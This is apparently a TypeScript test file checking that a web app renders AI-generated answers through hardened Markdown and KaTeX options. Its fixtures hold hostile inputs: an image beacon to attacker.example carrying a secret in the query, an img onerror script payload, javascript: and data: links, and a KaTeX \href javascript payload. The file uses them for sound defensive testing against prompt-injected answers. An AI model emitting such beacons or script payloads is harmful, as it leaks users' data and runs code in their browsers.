import assert from "node:assert";
import fs from "node:fs";
import path from "node:path";
import { test, describe } from "node:test";
import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import { markdownOptions, plainMarkdownOptions } from "../frontend/src/components/ui/markdown-options.ts";

/*
 * ARC-002: AI answers (whose text documents can influence, SEC-011) are
 * rendered as Markdown + KaTeX with a hardened configuration: no raw HTML,
 * no images (no beacon or exfiltration URL), links only http(s) and opened
 * with rel="noopener noreferrer nofollow", KaTeX without `trust`.
 *
 * Renders the REAL options with react-dom/server (no DOM). The page wiring
 * is checked statically: there is no DOM test runner in this repo.
 */

const render = (md: string) =>
  renderToStaticMarkup(React.createElement(ReactMarkdown, markdownOptions as any, md));

const FIXTURE = [
  "## Heading",
  "",
  "**bold**",
  "",
  "|a|b|",
  "|-|-|",
  "|1|2|",
  "",
  "$$x^2$$",
  "",
  "![beacon](https://attacker.example/x.png?q=secret)",
  "",
  "<img src=x onerror=alert(1)>",
  "",
  "[bad](javascript:alert(1)) [data](data:text/html,hi) [ok](https://e.test/page)",
].join("\n");

describe("ARC-002: hardened Markdown for AI answers", () => {
  test("headings, bold, tables and KaTeX math render", () => {
    const html = render(FIXTURE);
    assert.match(html, /<h2/);
    assert.match(html, /<strong>bold<\/strong>/);
    assert.match(html, /<table/);
    assert.match(html, /class="katex/);
  });

  test("no image, no raw HTML, no script URL", () => {
    const html = render(FIXTURE);
    assert.doesNotMatch(html, /<img/i);
    assert.doesNotMatch(html, /attacker\.example/);
    assert.doesNotMatch(html, /onerror/i);
    assert.doesNotMatch(html, /href="javascript:/i);
    assert.doesNotMatch(html, /href="data:/i);
  });

  test("http(s) links open in a new tab with rel noopener noreferrer nofollow", () => {
    const html = render(FIXTURE);
    assert.match(html, /<a href="https:\/\/e\.test\/page" target="_blank" rel="noopener noreferrer nofollow">ok<\/a>/);
  });

  test("KaTeX runs without trust and with size/expansion limits; single-$ inline math is kept", () => {
    const katexOptions = (markdownOptions.rehypePlugins as any[])[0][1];
    assert.strictEqual(katexOptions.trust, false);
    assert.strictEqual(typeof katexOptions.maxSize, "number");
    assert.strictEqual(typeof katexOptions.maxExpand, "number");
    assert.match(render("Energy $E=mc^2$ here"), /class="katex/);
    // \href is a trusted command: without trust it does not become a link.
    assert.doesNotMatch(render("$$\\href{javascript:alert(1)}{x}$$"), /href="javascript:/);
  });

  test("<br> written by the model becomes a line break (tables have no other way); other HTML is still dropped", () => {
    const html = render("|a|b|\n|-|-|\n|one<br>two|x<br/>y <b>bold</b> <sup>1</sup>|\n\nline<br>next");
    assert.match(html, /<td>one<br\/>\s*two<\/td>/);
    assert.match(html, /x<br\/>\s*y/);
    assert.match(html, /line<br\/>\s*next/);
    assert.doesNotMatch(html, /<b>|<sup>/);
    assert.doesNotMatch(html, /&lt;br/);
    const plain = renderToStaticMarkup(React.createElement(ReactMarkdown, plainMarkdownOptions as any, "|a|\n|-|\n|one<br>two|"));
    assert.match(plain, /one<br\/>\s*two/);
  });

  test("<br> with attributes or as a payload is not a break", () => {
    const html = render('a<br onclick="x">b <br><img src=x onerror=alert(1)>');
    assert.doesNotMatch(html, /onclick|onerror|<img/i);
  });

  test("the Q&A answer and the meeting summary render through the hardened MathMarkdown", () => {
    const root = path.join(__dirname, "..", "frontend", "src");
    const page = fs.readFileSync(path.join(root, "pages", "SemanticSearchPage.tsx"), "utf8");
    assert.match(page, /import \{ MathMarkdown \} from "\.\.\/components\/ui\/MathMarkdown"/);
    assert.match(page, /<MathMarkdown content=\{normalizeSourceMarkers\(answer\)\}/);
    const component = fs.readFileSync(path.join(root, "components", "ui", "MathMarkdown.tsx"), "utf8");
    assert.match(component, /\{\.\.\.markdownOptions\}/);
    assert.doesNotMatch(component, /rehype-raw/);
  });
});
